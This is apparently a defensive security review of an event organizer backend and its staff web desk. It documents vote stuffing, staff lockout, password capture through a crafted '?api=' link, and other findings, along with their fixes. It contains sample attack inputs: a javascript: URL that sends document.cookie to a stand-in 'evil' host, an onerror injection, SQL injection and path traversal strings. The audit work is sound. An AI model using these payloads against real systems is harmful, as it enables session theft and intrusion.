# BUGHUNT-4 — organizer backend + organizer desk: hostile-client review

Task `d15f17c2` · branch `bugfix/server-web-hardening` · reviewer: teodor-mistral
Method: started the real services locally on loopback (temp DB, the published SPEC demo key),
sent hostile requests, quoted the actual responses. No live host, no deploy, no third-party probe.

## 0. What is on this branch, and why

`server/org/**` lives on `feat/org-backend`, and the real desk (`organizer-web/api.js` +
`domain.js` + `app.js` + `poll.js`) lives on `feat/org-desk-a11y`; neither is on `main`, and no
single branch carries both. The audit needs the server under test **and** the client that consumes
it, so the first commit of this branch is a plain composition, no content changes:

| path | taken verbatim from |
|---|---|
| `server/org/**` (`server.mjs`, `reports.mjs`, `announce.mjs`, `heat.mjs`, `db.mjs`, `server.test.mjs`) | `origin/feat/org-backend` @ `049339c` |
| `organizer-web/**` (desk: `api.js`, `domain.js`, `app.js`, `poll.js`, `index.html`, tests) | `origin/feat/org-desk-a11y` @ `65d89ca` (newest of the two) |

Baseline before any patch: `node --test server/org/server.test.mjs server/heatmap/server.test.mjs organizer-web/*.test.js`
→ **111/111 pass**. After the patches and the new regression tests →
**126/126 pass** (22 org + 10 new org hardening + 20 heatmap + 74 desk, of which 5 are new).

Reproduce everything below:

```bash
# heatmap uplink (signs with the demo key, which is also org key_id 1)
HEAT_PORT=18911 HEAT_HOST=127.0.0.1 HEAT_ORGANIZER_TOKEN=heattok-0123456789abcdef \
HEAT_ORG_KEYS_PATH=$PWD/server/heatmap/fixtures/org_keys.test.json \
  node server/heatmap/server.mjs

# organizer backend: temp DB, SPEC demo signing seed, bootstrap lead token
ORG_PORT=18912 ORG_HOST=127.0.0.1 ORG_DB_PATH=/tmp/org.db ORG_HEAT_URL=http://127.0.0.1:18911 \
ORG_HEAT_TOKEN=heattok-0123456789abcdef \
ORG_SIGNING_SEED_HEX=9d61b19deffd5a60ba844af492ec2cc44449c5697b326919703bac031cae7f60 \
ORG_DESK_TOKEN=desktok-0123456789abcdef node server/org/server.mjs
```

`9d61b19d…` is the RFC 8032 test-vector seed the README calls the public demo key (pk
`d75a9801…511a`, `key_id 1`). Nothing here is a secret.

Severity scale: **High** = a hostile client gets data or availability it should not have;
**Medium** = needs a token, a config mistake or a click, still real; **Low** = hardening;
**Info** = noted, no action.

---

## 1. Findings (sorted by severity)

| # | Sev | File:line (pre-fix) | Finding | Proven by | Fixed here |
|---|-----|--------------------|---------|-----------|-----------|
| B4-1 | **High** | `server/org/server.mjs:877` (dedupe), `:825` (false comment) | "One vote per device" is keyed on the frame's attacker-chosen anonymous `src_id`, so **one device token can cast unlimited votes on one report** and fabricate an escalation | `probe-frames.mjs` §5: 5 votes from 1 token → `yes:5, status:"escalated"` | yes |
| B4-2 | **High** | `server/org/server.mjs:349` | The login limiter is **one global bucket** and counts before the user lookup: 10 anonymous requests/minute answer `429` for **every** staff account (total desk lockout) | 10 wrong passwords → the *correct* password and a second, untouched account both get `429 {"error":"rate_limited"}` | yes |
| B4-3 | **High** | `organizer-web/domain.js:1008` + `app.js:72` | `?api=<any https origin>` makes the desk POST the operator's **user name and password** to that origin, then run on its token | local listener received `{"user":"op1","pass":"correct-horse-battery"}` then `Bearer attacker-issued-token` | yes |
| B4-4 | Medium | `server/org/server.mjs:309` | The organizer budget (120/min) is **one shared bucket for all tokens**: one busy/misbehaving desk `429`s every other organizer | token A → 429 at request 118; token B → `429` on its first call | yes |
| B4-5 | Medium | `server/org/server.mjs:765` + RAM maps | Enrollment is free and the limiter map is keyed by attacker-chosen `install_pubkey`, **never evicted**: 60k unauthenticated requests added **60 MB** linear, no global cap, no `429` | RSS 91→152 MB for 60k requests, every one `401` | yes |
| B4-6 | Medium | `server/org/server.mjs:702–735` | The heat proxy reads levels out of an **unverified** upstream frame and **re-signs them with the organizer key**, and spreads the whole upstream body into the desk response | foreign-key frame → `resigned:true, upstream_frame_verified:false`, `injected_field:"<img src=x onerror=…>"` in the desk payload | yes |
| B4-7 | Medium | `organizer-web/domain.js:309`, `app.js:546` | `photo_url` reaches `href` with no scheme check: `esc()` escapes HTML, not `javascript:` | `mapReport().photoUrl === 'javascript:fetch("//evil/"+document.cookie)'` | yes |
| B4-8 | Medium-Low | `organizer-web/domain.js:588` | The desk labels a frame "**Signed**" that nothing verified (64 zero bytes in the signature slot) | `signatureStateOf(forged) === "signed"`, label "Signed" | yes |
| B4-9 | Low | `server/org/server.mjs:336` | Unauthenticated `/org/v1/health` publishes `heat.baseUrl` (internal host:port) | `{"heat":{"baseUrl":"http://127.0.0.1:18911",…}}` | yes |
| B4-10 | Low | `server/org/server.mjs:664, 682, 509` | Upstream/decoder error strings are echoed to the browser (`reason: String(err.message)`) — host, port, status line | `heat_write_timeout` carries the fetch error text | yes |
| B4-11 | Low | `server/org/announce.mjs:101, 53` | Control characters (`NUL`, `BEL`, `ESC[2J`) are **signed into the BCAST**; `zone_ids` up to 63 pass for a 32-zone venue | `{"kind":"alert","text":"\u0007\u0000bell nul \ud83d\ude00"}` → `201`; `zone_ids:[40,63]` → `201` | yes |
| B4-12 | Low | `server/org/server.mjs:372` | `DELETE /org/v1/session` answers `204` for a token it never revoked (device token, random string) | device token → `204` | yes |
| B4-13 | Low | `organizer-web/domain.js:860` | `Math.min(...lons)` over server-supplied geometry throws on big polygons and blanks the desk | 200k-point ring → `RangeError: Maximum call stack size exceeded` | yes |
| B4-14 | Low | `organizer-web/index.html:1–10` | No `Content-Security-Policy`, no referrer policy on the desk page | head has only `<title>`/`<link>` | yes |
| B4-15 | Low | `server/org/server.mjs` `createServer` | No explicit HTTP timeouts — Node defaults: `requestTimeout 300000`, `headersTimeout 60000`, `maxRequestsPerSocket 0` | printed from `http.createServer()` defaults | yes |
| B4-16 | Low | `server/org/server.mjs:785` | `device_tokens` gains a row per successful enroll (`INSERT` without rotation): unbounded DB growth per install | code + fixed test | yes |
| B4-17 | Low-OBS | `server/org/server.mjs` bootstrap block | Once `ORG_DESK_TOKEN` is signed out (revoked), a restart does **not** restore it: the `existing` lookup finds the revoked row and skips the insert | observation, not exploited | noted |
| B4-18 | Info | `server/org/server.mjs` `sendJson`/OPTIONS | `access-control-allow-origin: *` on an authenticated API. No cookies and no credentialed mode are used, so a foreign page cannot read the token — it can only *use* one it already has (which B4-3 is the way in). | `OPTIONS`/`GET` with `Origin: https://evil.example` | noted |

### B4-1 — one device, unlimited votes (vote stuffing)

`server/org/server.mjs:825` claimed *"A device may only originate reports under its OWN install
key (… this is a real identity check)"*. There is no such check: LOW-6 REPORT/VOTE frames are
self-signed by an **anonymous** key that travels inside the payload
(`core/reports/report.mjs:decodeFrame` verifies `src_id == SHA-256(pk)[0..8]` and the signature —
both self-certifying), and the vote dedupe was `WHERE report_id = ? AND voter = ?` with
`voter = frame.srcId`. A new anonymous keypair costs one `crypto.generateKeyPairSync`.

```
POST /device/v1/frames   (one enrolled device token, category 2 = threshold 3)
vote 1 src 1c69dbc659f63cc9 -> {"accepted":true,"yes":1,"status":"active","counted":true}
vote 2 src 82601f779daabc5d -> {"accepted":true,"yes":2,"status":"active","counted":true}
vote 3 src 53e7941db072d016 -> {"accepted":true,"yes":3,"status":"escalated","counted":true}   <-- false emergency
vote 4 src 3d05caabc8619235 -> {"accepted":true,"yes":4,"status":"escalated","counted":true}
vote 5 src 77fb346bb6b48ae6 -> {"accepted":true,"yes":5,"status":"escalated","counted":true}
GET /device/v1/reports/active -> {"report_id":"788fa561f3caf3f8","yes":5,"status":"escalated"}
```

Consequence: one phone on the venue Wi-Fi makes "medical emergency / fire / fight" look confirmed
for every desk and every phone. LOW-6 §5 says *"each install generates one Ed25519 key pair, used
only for REPORT/VOTE"* and §4 says *"1 vote per (report, voter src_id)"* — the server had the
device identity in hand (`device_tokens.install_pk`) and did not use it.

Fix: `votes.install_pk` column (+ migration), dedupe and "first vote wins" now match
`report_id = ? AND (voter = ? OR install_pk = ?)`, on both the live and the pending path. The
frame keeps its anonymity; the *device* is the counting unit. `server/org/hardening.test.mjs` →
`one device token cannot stuff votes with throwaway voter keys`.

Same probe after the fix:

```
vote 1 -> {"yes":1,"status":"active","counted":true}
vote 2 -> {"yes":1,"status":"active","counted":false}
vote 5 -> {"yes":1,"status":"active","counted":false}
```

### B4-2 — ten requests lock the whole staff out

`server/org/server.mjs:349`: `rateLimited(orgHits, 'login', 10, 60)` — one bucket named `login`,
incremented **before** the user lookup, so unknown names burn the budget too.

```
# 10 x POST /org/v1/session {"user":"op1","pass":"wrong-N"}  -> 401 each
POST /org/v1/session {"user":"op1","pass":"correct-horse-battery"} -> 429 {"error":"rate_limited"}
POST /org/v1/session {"user":"op2","pass":"correct-horse-battery"} -> 429 {"error":"rate_limited"}
```

Consequence: unauthenticated, credential-free staff lockout that a phone can hold open forever
(10 requests/minute) during an event. Fix: per-account bucket (10/min) + a generous server-wide
ceiling (`login:*`, 100/min) that only bounds scrypt CPU. After: `op1` → 429, `op2` → 200.

Residual (documented, not fixed): the attack can still lock **one named account** for 60 s; that is
the usual trade-off, and it no longer touches other staff.

### B4-3 — `?api=` hands the staff password to whoever wrote the link

`organizer-web/domain.js:1008` accepted any `http(s)` override; `app.js:72` feeds it straight into
`createOrgApi({ baseUrl })`, and `api.login()` posts `{user, pass}` to `baseUrl + "/session"`.

```
GET  https://<desk-host>/organizer-web/?api=https://collect.example     (victim clicks, signs in)
-> resolveApiBase -> {"baseUrl":"https://collect.example","source":"query"}
-> POST https://collect.example/org/v1/session {"user":"op1","pass":"correct-horse-battery"}
-> POST https://collect.example/org/v1/reports  authorization: Bearer attacker-issued-token
```

Consequence: phishing-quality credential capture (and then every desk action runs on the attacker's
token, i.e. a fully fake desk). Fix: same-origin **path** overrides (`?api=/proxy`) and same-origin
absolute URLs stay allowed; a foreign origin needs to be listed in
`<meta name="linkup-api-origins">` (empty by default) *and* in the page CSP `connect-src`. The
rejection is now visible on the login screen with the reason (`origin_not_allowlisted`).
Test: `organizer-web/hardening.test.js` → `a crafted ?api= link cannot send a staff password to
another origin`.

### B4-4 — one token starves every organizer

`server/org/server.mjs:309`: `rateLimited(orgHits, 'org', 120, 60)` — a single bucket for the whole
service, checked on every authenticated request. The desk polls 4 endpoints every 5 s (≈48/min per
operator), so two operators plus any retry loop are already at the ceiling.

```
token A (organizer op1): 117 x 200, then 429 at #118
token B (organizer op2): 429, 429, 429        <-- never sent a request before
no token:                401
```

Fix: bucket keyed by `tok:<sha256(token)>`; limiter tables are bounded (see B4-5). After: token A
gets 5 x 429 out of 125, token B is `200`.

### B4-5 — free enrollment + never-evicted limiter map = unauthenticated RAM exhaustion

`server/org/server.mjs:765`: `rateLimited(deviceReportTimes, 'enroll:' + pk, 10, 3600)` runs
**before** the signature check and keys the table on the attacker's own `install_pubkey`. Nothing
evicts entries, and the per-key window is not a ceiling because keys are free.

```
20k enroll requests with distinct keys (garbage signatures) -> all 401, RSS  91 MB -> 126 MB
+40k more                                                  -> all 401, RSS 152 MB   (+60 MB, linear, no 429)
```

Fix: (a) `trimRateMap()` keeps every limiter table at ≤ `maxTrackedKeys` (4096) with expired-window
pruning first; (b) a server-wide budget of `maxNewDevicesPerHour` (240) NEW install keys per hour →
`429 {"error":"enroll_budget_exhausted"}`; (c) one live token per install (`DELETE` before
`INSERT`, also fixes B4-16). After: 4 rounds x 20k requests add **0** to RSS (143–144 MB, flat);
a fresh key now hits the budget instead of the map.

### B4-6 — unverified upstream heat becomes organizer-authentic

`server/org/server.mjs:702`: when `decodeHeatmapFrame` fails, the proxy parsed the levels out of the
**unauthenticated** frame and re-signed them with the organizer key (`resigned:true`), then spread
the upstream body into its own response (`...upstream`, line 735).

```
environment: ORG_HEAT_URL -> a local server that answers /heatmap with a HEATMAP frame signed by
a key this deployment does not carry, plus injected_field:"<img src=x onerror=alert(domain)>"

GET /org/v1/heat (lead token) ->
{"injected_field":"<img src=x onerror=alert(document.domain)>",
 "upstream_frame_verified":false, "resigned":true, "resigned frame len":252, "zones":32}
```

Consequence: whatever answers `ORG_HEAT_URL` (misconfigured, compromised, or a redirect) decides
crowd levels that the desk shows as "exactly what the organizer service published" and phones
verify against `org_keys.json`. Fix: refuse with `503 heat_upstream_unverified` unless
`ORG_HEAT_ALLOW_UNVERIFIED=1` (explicit opt-in for a local uplink that really signs with a foreign
key), and answer with a whitelisted envelope only (`ok, frame_hex, snapshot_at, ttl_sec,
zone_count, zones, upstream_frame_verified, upstream_decode_error, resigned, cached, stale_reason`).
Test: `an unverifiable heat snapshot is refused, not re-signed as organizer data`.

### B4-7 — `javascript:` in an href

`organizer-web/domain.js:309` passed `photo_url` through untouched; `app.js:546` builds
`<a href="${esc(report.photoUrl)}" …>`. `esc()` escapes `& < > " '` — the scheme survives:

```
mapReport({photo_url:'javascript:fetch("//evil/"+document.cookie)'}).photoUrl
  -> 'javascript:fetch("//evil/"+document.cookie)'
esc(...) -> 'javascript:fetch(&quot;//evil/&quot;+document.cookie)'
<a href="javascript:fetch(&quot;//evil/&quot;+document.cookie)" target="_blank">
```

The current server never sends `photo_url`, so this is latent — but B4-3 (or any compromised API)
is enough to reach it. Fix: `safeExternalUrl()` allows only `http:`/`https:` and same-origin
relative paths; `mapReport` stores `null` otherwise, so no anchor is rendered. Test:
`only http(s) and relative URLs reach an href`.

### B4-8 — the desk says "Signed" about a signature nothing checked

`organizer-web/domain.js:588`: `signatureStateOf` returned `"signed"` for any `structure_ok` frame.
A BCAST with 64 zero bytes in the signature slot passed every structural check:

```
inspectSignedFrame(forged) -> {"state":"structure_ok","problems":[]}
signatureStateOf(forged)   -> "signed"  (label "Signed")
```

Fix: `structure_only` ("Structure OK, signature not verified"); `signed` is reserved for a response
carrying the server's own `verify.ok`. CSS state added; existing desk tests updated to the honest
labels.

### B4-9…B4-16 — smaller ones, all fixed

* **B4-9** `/org/v1/health` → `heat: {configured, cached, last_error}`; no `baseUrl`.
  Test: `health no longer publishes the upstream heat URL`.
* **B4-10** upstream/decoder errors collapse into `timeout | invalid_body | unverified |
  upstream_error` (`publicHeatReason`); `heat_write_timeout.reason` is `upstream_timeout`.
* **B4-11** `hasControlChars()` rejects `\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f` in
  alert `text`, `title`, `body`, `stage`, `act`, `next`; `validateAudience` is bounded by the real
  `zone_count`. Test: `announcements refuse control characters and zones outside the venue`.
* **B4-12** logout revokes by hash and only answers `204` when a row changed.
  Test: `signing out needs a real organizer session`.
* **B4-13** the map extent is computed with a loop, capped at `MAX_PROJECTION_POINTS` (200 000).
  Test: `a huge server-supplied polygon cannot take the desk down`.
* **B4-14** `index.html` now carries a CSP (`default-src 'none'; script-src 'self';
  style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; base-uri 'none';
  form-action 'none'; frame-src 'none'`), `referrer: no-referrer` and the empty
  `linkup-api-origins` allowlist. Test: `the desk page carries a strict CSP…`.
* **B4-15** `server.requestTimeout = 30 s`, `headersTimeout = 20 s`, `keepAliveTimeout = 5 s`,
  `maxHeadersCount = 64`, `maxRequestsPerSocket = 512`.
  Test: `http timeouts are explicit, not Node's 300 s default`.
* **B4-16** one live device token per install (rotation), see B4-5.

---

## 2. Patches on this branch

```
server/org/server.mjs   per-token org budget • per-account login budget + CPU ceiling •
                        bounded limiter tables (maxTrackedKeys) • new-device hourly budget •
                        one live token per install • votes keyed by install_pk •
                        heat: no re-sign of unverified frames, whitelisted envelope,
                        enum reasons • health without baseUrl • explicit HTTP timeouts
server/org/db.mjs       votes.install_pk (+ in-place migration for existing files, + index)
server/org/announce.mjs control characters rejected • audience bounded by zoneCount
organizer-web/domain.js resolveApiBase allowlist (same-origin by default) • safeExternalUrl •
                        signatureStateOf: signed only when the server verified •
                        loop-based bbox + MAX_PROJECTION_POINTS
organizer-web/app.js    allowlist from <meta linkup-api-origins>, rejection reason on the login card
organizer-web/index.html CSP + referrer policy + empty api-origin allowlist
organizer-web/styles.css .sig-pill[data-state="structure_only"]
server/org/hardening.test.mjs   10 tests (all of the server findings above + DB migration)
organizer-web/hardening.test.js  5 tests (desk findings above)
```

Existing tests that encoded the old, wrong behaviour were updated (not deleted): the desk's
"Signed" label in `domain.test.js` (3 assertions) and the `?api=` cross-origin override
(1 assertion, now needs an allowlist entry).

## 3. Checked and clean

Each of these was probed against the running service and behaved correctly — listed so the next
auditor does not redo them.

| Area | Probe | Result |
|---|---|---|
| Body cap | 8 KB / 200 KB bodies, declared **and** `transfer-encoding: chunked` | `413 {"error":"body_too_large"}` |
| JSON robustness | `{bad json`, `"x"`, `null`, `123`, `true`, `[]`, 1900-deep nested array | `400 invalid_json` / `400 invalid_credentials_body`, no crash |
| Numeric coercion | `1e999`→Infinity, `-1`, `2.5`, `"2"` on heat `level`, `ts`, `since`, `priority`, `crowd`, `queue_min` | rejected with a specific 400 |
| Negative / huge ids | `/org/v1/heat/-1`, `/heat/999`, `/heat/0x10`, `/pois/폭발`, `/reports/６0…` (fullwidth) | `404` (route regex), `400 invalid_zone` for in-range shape |
| Path traversal | `--path-as-is /org/v1/../../etc/passwd`, `..%2f..%2fetc%2fpasswd`, `/pois/../../etc` | `404`, no file read |
| Absolute-form request line | `GET http://evil.example/org/v1/health HTTP/1.1` on a raw socket | served normally, nothing proxied |
| SQL injection | login `op1' OR 1=1 --`, `status=active' OR 1=1 --`, `since=0;DROP TABLE reports` | parameterized: `401`, filtered `200`, `400 invalid_since`; tables intact |
| Host header | `Host: evil.example` on health + a desk route | irrelevant: the handler never reads `Host`; identical response |
| Forwarded-IP trust | `X-Forwarded-For` / `CF-Connecting-IP: 10.0.0.1` on the org service | ignored (no IP-keyed logic there); the heatmap service honours `CF-Connecting-IP` only from `HEAT_TRUSTED_PROXIES` (default loopback) |
| Bearer parsing | `Bearer devtok`, `bearer <tok>`, `Token <tok>`, `Bearer  <tok>  ` | strict `Bearer `, length ≥ 16, trimmed; no compare of secrets in JS |
| Token storage | tokens are looked up by `sha256(token)` — no plaintext token in the DB | `/org/v1/whoami` + schema |
| Role discipline | full matrix of 12 routes x {no token, organizer, device token} | `401` unauthenticated, `403` wrong role (`/users` is lead-only), device tokens confined to `/device/v1/**` |
| Frame validation | uppercase hex, odd length, garbage, 255-hop header, wrong `dst_id`, reserved `src_id`, bad `ver`, `category` 10..255, out-of-bbox fix, wrong per-category TTL, bad signature | one decoder (`core/reports`) rejects each with a reason; nothing reaches the DB |
| Duplicate `msg_id` | same REPORT frame twice; a different frame with an existing `msg_id` | idempotent `{accepted:true,duplicate:true}`, existing row untouched (frozen ruling) |
| Pending-vote cap | votes for unknown report ids | `ORG_REPORT_CONSTANTS.maxPendingVotes` (1024) enforced → `429 pending_limit` |
| Announcement budgets | 201-byte ASCII, 67 x 3-byte characters, unknown fields, `expires_ts:-5`, `crowd:5` | byte-accurate rejections (`text_too_long`, `unknown_field:*`, …) |
| Heat override | `level` 0/4/null accepted; 5,-1,2.5,"2",Infinity rejected; zone 999 | `400 invalid_level` / `400 invalid_zone`, forward only after auth |
| Desk escaping | every `innerHTML` sink fed server strings (report/zones/POI/announcement/heat labels) | all go through `esc()`/`textContent`; `mapHeat`/`mapVenues` clamp zones, levels, reporters |
| Desk secrets | `console.*`, `debugger`, `localStorage` in the desk modules | none; token in memory, sessionStorage only when the operator ticks the box (unchecked by default) |
| Heatmap service | `MAX_LOC_MAILBOXES` + TTL prune + eviction, `constantTimeStringEqual` on the organizer token, organizer `updated_at` clock skew checked at read (`maxClockSkewSec`) | clean; it is the org backend that lacked the bounds |

## 4. Residual risks (deliberately not fixed here)

1. **Sybil across devices.** B4-1 fixes *one device, many votes*. One attacker with many device
   keypairs (bounded to `maxNewDevicesPerHour`) is the LOW-6 §5.1 known limit; a real fix needs
   attestation or a per-IP-prefix budget (the heatmap service already does the latter for its
   `/crowd` uplink). Out of scope: needs a product decision.
2. **`ORG_HEAT_ALLOW_UNVERIFIED=1`** re-introduces B4-6 by explicit operator choice.
3. **Per-account login lockout** can still be aimed at one named account (60 s).
4. **CORS `*`** (B4-18) stays: nothing in this surface is cookie-based, and narrowing it would
   need the deployment's real desk origins, which `deploy/uplink/**` — outside this task's scope —
   would have to supply.
5. **Report frames are still self-signed by an anonymous key** (B4-1's report half). That is
   LOW-6 §5 by design; the device-level cap (`3 REPORTs / 10 min`, now bounded by the enroll
   budget) is what stops a single install. Making the reporter key *the* install key would be a
   client protocol change for iOS/Android, so only the vote path — where the harm is a fabricated
   emergency — was closed server-side.
